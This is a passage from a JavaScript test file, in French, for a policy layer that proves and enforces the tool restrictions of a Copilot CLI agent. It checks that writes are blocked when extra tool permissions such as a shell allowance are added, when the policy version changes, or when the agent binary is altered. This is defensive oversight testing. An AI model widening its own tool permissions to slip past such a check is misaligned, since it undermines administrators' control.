    assert.equal(r.resultats.sondes.curl.etat === 'sans-objet' || r.resultats.sondes.curl.etabli_par, 'trace-cli'.length ? r.resultats.sondes.curl.etabli_par || true : true);
    // Le rapport est gardé pour l'administrateur, et s'exporte.
    const exp = await app.api('GET', '/api/agent/preuve');
    assert.equal(exp.status, 200);
    assert.equal(exp.body.ok, true);
    assert.equal(exp.body.version_cli, '2.1.0');
    assert.match(exp.body.restrictions, /^[0-9a-f]{64}$/);
    assert.doesNotThrow(ecrire);
    const ev = preuves.at(-1);
    assert.equal(ev.ok, true);
    assert.equal(ev.politique, 'pol-1');
    assert.match(ev.empreinte, /^[0-9a-f]{64}$/);

    // La preuve est liée aux RESTRICTIONS qu'elle a vues : un outil ajouté à l'argv d'écriture la rend caduque.
    const pol0 = agentpolicy.argvCopilot({ extra: [], kind: 'code', bin: lien });
    const argvEcr = [...pol0.extra, ...pol0.args];
    const finale = (argv) => agentpolicy.controlerArgvFinal({ backend: 'copilot', bin: lien, lecture: false, argv });
    assert.doesNotThrow(() => finale(argvEcr), 'les restrictions prouvées');
    assert.throws(() => finale([...argvEcr, '--allow-tool', 'shell(make*)']), (e) => e.motif === 'copilot-non-prouve');

    // Une nouvelle version de la politique redemande la preuve.
    relire({ version: 'pol-2', agents: { copilot: { exiger_prouve: true } } });
    await conformite.preparer(lien, 'copilot');
    assert.throws(ecrire, (e) => e.motif === 'copilot-non-prouve');
    relire({ version: 'pol-1', agents: { copilot: { exiger_prouve: true } } });
    await conformite.preparer(lien, 'copilot');
    assert.doesNotThrow(ecrire);
    // Un binaire modifié aussi (nouvelle empreinte).
    fs.appendFileSync(fs.realpathSync(lien), '\n// modifié\n');
    conformite.oublier();
    await conformite.preparer(lien, 'copilot');
    assert.throws(ecrire, (e) => e.motif === 'copilot-non-prouve');

    // Hors politique : jamais la batterie (la sonde d'avant, qui ne la demande pas).
    relire(null);
    faux.oublier();
    await prouver('sonde=bien');
    assert.ok(!faux.appels().some((x) => x.genre === 'sonde'));
  });
});
